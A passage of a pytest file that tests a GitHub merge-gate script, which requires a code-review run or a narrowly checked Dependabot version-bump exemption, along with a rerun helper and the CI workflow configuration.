def test_a_workflow_change_must_be_only_an_action_version(gate: Any, patch: str) -> None:
    refused(gate, dependabot_fake([changed(WORKFLOW, patch)]))


@pytest.mark.parametrize(
    "files",
    [
        [changed("pyproject.toml", PYPROJECT_PATCH)],
        [changed("uv.lock", LOCK_PATCH)],
        [changed("src/x.py", "@@ -1 +1 @@\n-a\n+b")],
        [changed("Dockerfile", DOCKER_PATCH), changed("uv.lock", LOCK_PATCH)],
        [changed("Dockerfile", DOCKER_PATCH), changed("src/x.py", "@@ -1 +1 @@\n-a\n+b")],
        [changed("sub/Dockerfile", DOCKER_PATCH)],
        [changed("Dockerfile.dev", DOCKER_PATCH)],
        [changed(".github/workflows/x.txt", TAG_PATCH)],
        [changed(".github/workflows/sub/x.yml", TAG_PATCH)],
        [changed(".github/dependabot.yml", TAG_PATCH)],
        [changed("Dockerfile", DOCKER_PATCH, status="renamed", previous_filename="Old")],
        [changed("Dockerfile", DOCKER_PATCH, previous_filename="Old")],
        [changed("Dockerfile", DOCKER_PATCH, status="added")],
        [changed("Dockerfile", DOCKER_PATCH, status="removed")],
        [{"filename": "Dockerfile", "status": "modified"}],
        [changed("Dockerfile", None)],
        [changed("Dockerfile", DOCKER_PATCH), changed("Dockerfile", DOCKER_PATCH)],
        [],
    ],
)
def test_dependabot_exemption_refuses_other_files_and_odd_entries(
    gate: Any, files: list[dict[str, Any]]
) -> None:
    refused(gate, dependabot_fake(files))


@pytest.mark.parametrize(
    "counts",
    [
        {"additions": 2, "deletions": 2},  # a patch cut off after the version change
        {"additions": 1, "deletions": 2},
        {"additions": 2, "deletions": 1},
        {"additions": 0, "deletions": 0},
        {"additions": "1", "deletions": 1},
        {"additions": True, "deletions": True},
        {"additions": None, "deletions": None},
    ],
)
def test_a_patch_that_does_not_match_the_change_counts_fails_closed(
    gate: Any, counts: dict[str, Any]
) -> None:
    # GitHub cuts off a long patch; an omitted `RUN` edit after the FROM change must not pass.
    for path, patch in (("Dockerfile", DOCKER_PATCH), (WORKFLOW, TAG_PATCH)):
        with pytest.raises(gate.GateError, match="change counts"):
            judge(gate, dependabot_fake([changed(path, patch, **counts)]))


def test_missing_change_counts_fail_closed(gate: Any) -> None:
    entry = changed("Dockerfile", DOCKER_PATCH)
    del entry["additions"]
    with pytest.raises(gate.GateError, match="change counts"):
        judge(gate, dependabot_fake([entry]))


@pytest.mark.parametrize(
    "patch",
    [
        DOCKER_PATCH.replace("\n ENV", "\n\\ No newline at end of file\n ENV"),
        "@@ -1 +1 @@\n-FROM python:3.14\n\\ No newline at end of file\n+FROM python:3.15",
        "@@ -1 +1 @@\n-FROM python:3.14\n+FROM python:3.15\n\\ No newline at end of file",
    ],
)
def test_a_bump_that_changes_the_final_newline_is_not_version_only(gate: Any, patch: str) -> None:
    refused(gate, dependabot_fake([changed("Dockerfile", patch)]))


@pytest.mark.parametrize("login", [["dependabot"], {"x": "dependabot"}, 7, True])
def test_an_odd_bot_login_falls_back_to_kody_without_raising(gate: Any, login: Any) -> None:
    refused(gate, dependabot_fake(author={"__typename": "Bot", "login": login}))


def selection(query: str) -> dict[str, Any]:
    """The query's selection set as nested dicts (a leaf is None); arguments are skipped."""
    tokens = re.findall(r"[{}]|\([^)]*\)|[A-Za-z_]\w*", query)

    def parse(i: int) -> tuple[dict[str, Any], int]:
        fields: dict[str, Any] = {}
        while tokens[i] != "}":
            name = tokens[i]
            i += 1
            if tokens[i].startswith("("):
                i += 1
            if tokens[i] == "{":
                fields[name], i = parse(i + 1)
            else:
                fields[name] = None
        return fields, i + 1

    start = tokens.index("{")  # past `query` and its variables
    return parse(start + 1)[0]


def prune(data: Any, wanted: Any) -> Any:
    """Keep only what the query selected, as GitHub does."""
    if wanted is None:
        return data
    if isinstance(data, list):
        return [prune(item, wanted) for item in cast("list[Any]", data)]
    if isinstance(data, dict):
        return {
            key: prune(value, wanted[key])
            for key, value in cast("dict[str, Any]", data).items()
            if key in wanted
        }
    return data


class QueryAware(Fake):
    """GraphQL answers cut down to the fields the query selects."""

    def graphql(self, query: str, variables: Mapping[str, Any]) -> Any:
        page = super().graphql(query, variables)
        return {"data": prune(page["data"], selection(query))}


def test_the_query_asks_for_every_identity_field_the_exemption_reads(gate: Any) -> None:
    # The fixtures above answer with fields whether or not the query selects them; here a missing
    # selection would show up as the exemption refusing, as it would on GitHub.
    fake = dependabot_fake()
    assert judge(gate, QueryAware(fake.pages, fake.rest_answers)) == []
    for dropped in (
        "author { __typename login }",
        "authors(first: 5) { totalCount nodes { name email user { login } } }",
        "committer { email user { login } }",
        "signature { isValid wasSignedByGitHub signer { login } }",
    ):
        assert dropped in gate.QUERY
        fake = dependabot_fake()
        aware = QueryAware(fake.pages, fake.rest_answers)
        gate_query = gate.QUERY
        try:
            gate.QUERY = gate_query.replace(dropped, "")
            refused(gate, aware)
        finally:
            gate.QUERY = gate_query


def test_dependabot_exemption_fails_closed_on_an_unreadable_file_list(gate: Any) -> None:
    fake = dependabot_fake()
    fake.rest_answers[PR_FILES] = gate.GateError("down")
    with pytest.raises(gate.GateError):
        judge(gate, fake)
    for bad in ({"message": "not a list"}, None):
        fake = dependabot_fake()
        fake.rest_answers[PR_FILES] = bad
        with pytest.raises(gate.GateError):
            judge(gate, fake)


def test_dependabot_file_pages_are_followed_and_a_runaway_list_raises(gate: Any) -> None:
    pages = {1: [changed(f".github/workflows/{i}.yml", TAG_PATCH) for i in range(100)]}
    pages[2] = [changed("Dockerfile", DOCKER_PATCH)]

    class Paged(Fake):
        def rest(self, path: str) -> Any:
            if path.startswith(PR_FILES):
                self.paths.append(path)
                return pages[int(path.rsplit("page=", 1)[1])]
            return super().rest(path)

    fake = dependabot_fake()
    paged = Paged(fake.pages, {})
    assert judge(gate, paged) == []
    assert len([p for p in paged.paths if p.startswith(PR_FILES)]) == 2

    class Endless(Fake):
        def rest(self, path: str) -> Any:
            if path.startswith(PR_FILES):
                page = int(path.rsplit("page=", 1)[1])
                return [changed(f".github/workflows/{page}-{i}.yml", TAG_PATCH) for i in range(100)]
            return super().rest(path)

    with pytest.raises(gate.GateError, match="more than"):
        judge(gate, Endless(dependabot_fake().pages, {}))


def test_dependabot_exemption_still_checks_that_the_pr_did_not_move(gate: Any) -> None:
    fake = dependabot_fake()
    fake.rest_answers["/repos/o/r/pulls/7"] = {"head": {"sha": B}, "base": {"sha": BASE}}
    with pytest.raises(gate.GateError, match="moved while"):
        judge(gate, fake)


def test_main_names_the_dependabot_exemption_and_otherwise_prints_ok(
    gate: Any, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    stub_client(gate, monkeypatch, dependabot_fake())
    assert gate.main(["--repo", "o/r", "--pr", "7"]) == 0
    assert capsys.readouterr().out.strip() == "ok (accepted as a Dependabot version bump)"
    stub_client(gate, monkeypatch, release_fake())
    assert gate.main(["--repo", "o/r", "--pr", "7"]) == 0
    assert capsys.readouterr().out.strip() == "ok"


def test_main_prints_an_error_line_per_refusal(
    gate: Any, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    stub_client(gate, monkeypatch, Fake([payload([commit(A, [])])]))
    assert gate.main(["--repo", "o/r", "--pr", "7"]) == 1
    assert "::error title=Merge gate::no 'Kody Code Review' run" in capsys.readouterr().out


def test_main_fails_closed_on_any_error(
    gate: Any, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    class Boom(Fake):
        def graphql(self, query: str, variables: Mapping[str, Any]) -> Any:
            raise RuntimeError("API error")

    stub_client(gate, monkeypatch, Boom([]))
    assert gate.main(["--repo", "o/r", "--pr", "7"]) == 1
    assert "could not read the pull request" in capsys.readouterr().out


def test_main_without_token_fails(gate: Any, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv("GITHUB_TOKEN", raising=False)
    assert gate.main(["--repo", "o/r", "--pr", "7"]) == 1


def test_main_prints_ok_with_a_reviewed_commit(
    gate: Any, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    fake = Fake([payload([commit(A, [suite([run()])])], head=A)], {PR_FILES: files("docs/a.md")})
    stub_client(gate, monkeypatch, fake)
    assert gate.main(["--repo", "o/r", "--pr", "7"]) == 0
    assert capsys.readouterr().out.strip() == "ok"


class Response:
    def __init__(self, body: str) -> None:
        self.body = body

    def __enter__(self) -> Response:
        return self

    def __exit__(self, *_exc: object) -> None:
        return None

    def read(self, *_size: int) -> bytes:
        return self.body.encode()


def test_client_turns_http_errors_into_gate_errors(
    gate: Any, monkeypatch: pytest.MonkeyPatch
) -> None:
    def refuse(*_args: Any, **_kwargs: Any) -> Any:
        raise urllib.error.HTTPError("u", 502, "bad gateway", Message(), None)

    monkeypatch.setattr(gate.urllib.request, "urlopen", refuse)
    graphql, rest = gate.client("t", "https://api.example.test")
    with pytest.raises(gate.GateError):
        graphql("query", {})
    with pytest.raises(gate.GateError):
        rest("/repos/o/r/pulls/7/files")


@pytest.mark.parametrize(
    "body", ['{"errors": [{"message": "x"}], "data": null}', '{"nodata": 1}', "not json", "[]"]
)
def test_client_rejects_graphql_errors_and_bad_bodies(
    gate: Any, monkeypatch: pytest.MonkeyPatch, body: str
) -> None:
    def answer(*_args: Any, **_kwargs: Any) -> Response:
        return Response(body)

    monkeypatch.setattr(gate.urllib.request, "urlopen", answer)
    graphql, _rest = gate.client("t", "https://api.example.test")
    with pytest.raises(gate.GateError):
        graphql("query", {})


# The rerun helper -----------------------------------------------------------------------------


def jobs(gate_conclusion: str | None) -> dict[str, Any]:
    return {
        "jobs": [
            {"id": 11, "name": "check (python 3.14)", "conclusion": "failure"},
            {"id": 12, "name": "check (python 3.15)", "conclusion": "success"},
            {"id": 13, "name": "Merge gate", "conclusion": gate_conclusion},
        ]
    }


def ci(status: str = "completed", attempt: int = 1) -> dict[str, Any]:
    return {
        "workflow_runs": [
            {"id": 98, "status": status, "run_attempt": 1, "pull_requests": [{"number": 8}]},
            {"id": 99, "status": status, "run_attempt": attempt, "pull_requests": [{"number": 7}]},
        ]
    }


PULL = {"number": 7, "state": "open", "head": {"sha": A}}
RUNS = "/repos/o/r/actions/workflows/ci.yml/runs"
JOBS = "/repos/o/r/actions/runs/99/jobs"


def decide(rerun: Any, runs: Any, job_list: Any) -> tuple[str, str | None]:
    fake = Fake([], {RUNS: runs, JOBS: job_list})
    return rerun.decide(fake.rest, "o/r", PULL)


def test_rerun_targets_the_failed_gate_job(rerun: Any) -> None:
    message, job = decide(rerun, ci(), jobs("failure"))
    assert job == "13"
    assert "did not pass" in message


@pytest.mark.parametrize(
    ("runs", "job_list"),
    [
        (ci(status="in_progress"), jobs(None)),
        (ci(attempt=5), jobs("failure")),
        (ci(), jobs("success")),
        ({"workflow_runs": []}, jobs("failure")),
    ],
)
def test_rerun_leaves_other_states_alone(rerun: Any, runs: Any, job_list: Any) -> None:
    assert decide(rerun, runs, job_list)[1] is None


def test_rerun_finds_prs_by_commit_and_skips_closed_ones(rerun: Any) -> None:
    fake = Fake(
        [], {f"/repos/o/r/commits/{A}/pulls": [PULL, {**PULL, "number": 8, "state": "closed"}]}
    )
    assert [p["number"] for p in rerun.open_prs(fake.rest, "o/r", None, A, False)] == [7]


def test_rerun_only_posts_when_the_rule_now_passes(
    rerun: Any, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    posted: list[str] = []
    answers = {
        "/repos/o/r/pulls": [PULL],
        RUNS: ci(),
        JOBS: jobs("failure"),
        PR_FILES: files("docs/a.md"),
    }
    fake = Fake([payload([commit(A, [suite([run()])])], head=A)], answers)
    refused = Fake([payload([commit(A, [])], head=A)], answers)

    def wire(chosen: Fake) -> None:
        def stub(*_args: Any) -> tuple[Any, Any]:
            return chosen.graphql, chosen.rest

        monkeypatch.setenv("GITHUB_TOKEN", "t")
        monkeypatch.setattr(rerun, "client", stub)

        def record(_token: str, _url: str, _repo: str, job: str) -> None:
            posted.append(job)

        monkeypatch.setattr(rerun, "post", record)

    wire(refused)
    assert rerun.main(["--repo", "o/r", "--all-open"]) == 0
    assert posted == []
    assert "still refused" in capsys.readouterr().out
    wire(fake)
    assert rerun.main(["--repo", "o/r", "--all-open"]) == 0
    assert posted == ["13"]


def test_rerun_ignores_another_pull_requests_run_with_the_same_head(rerun: Any) -> None:
    only_other = {
        "workflow_runs": [
            {"id": 98, "status": "completed", "run_attempt": 1, "pull_requests": [{"number": 8}]}
        ]
    }
    message, job = decide(rerun, only_other, jobs("failure"))
    assert job is None
    assert "no ci.yml run of this pull request" in message


def test_rerun_all_open_lists_open_prs(rerun: Any) -> None:
    fake = Fake([], {"/repos/o/r/pulls": [PULL, {**PULL, "number": 9, "state": "closed"}]})
    assert [p["number"] for p in rerun.open_prs(fake.rest, "o/r", None, None, True)] == [7]


def test_ci_workflow_adds_a_last_merge_gate_job() -> None:
    workflow = yaml.safe_load((ROOT / ".github/workflows/ci.yml").read_text())
    names = list(workflow["jobs"])
    assert names[-1] == "merge-gate"
    job = workflow["jobs"]["merge-gate"]
    assert job["name"] == "Merge gate"
    assert job["needs"] == ["check"]
    assert "!cancelled()" in job["if"]
    assert job["permissions"] == {
        "contents": "read",
        "pull-requests": "read",
        "checks": "read",
    }
    base, head = job["steps"][0], job["steps"][1]
    assert base["with"]["ref"] == "${{ github.event.repository.default_branch }}"
    assert head["with"]["path"] == "head"
    run_step = job["steps"][-1]["run"]
    assert "python3 -I" in run_step
    assert "base/scripts/merge_gate.py" in run_step


def test_rerun_workflow_runs_the_default_branch_script_without_pull_request_target() -> None:
    workflow = yaml.safe_load((ROOT / ".github/workflows/merge-gate-rerun.yml").read_text())
    assert set(workflow[True]) == {
        "pull_request",
        "pull_request_review",
        "check_run",
        "workflow_run",
    }
    assert workflow["permissions"]["actions"] == "write"
    assert workflow[True]["workflow_run"]["workflows"] == ["CI"]
    steps = workflow["jobs"]["rerun"]["steps"]
    assert steps[0]["with"]["ref"] == "${{ github.event.repository.default_branch }}"
    assert "Kody Code Review" in workflow["jobs"]["rerun"]["if"]
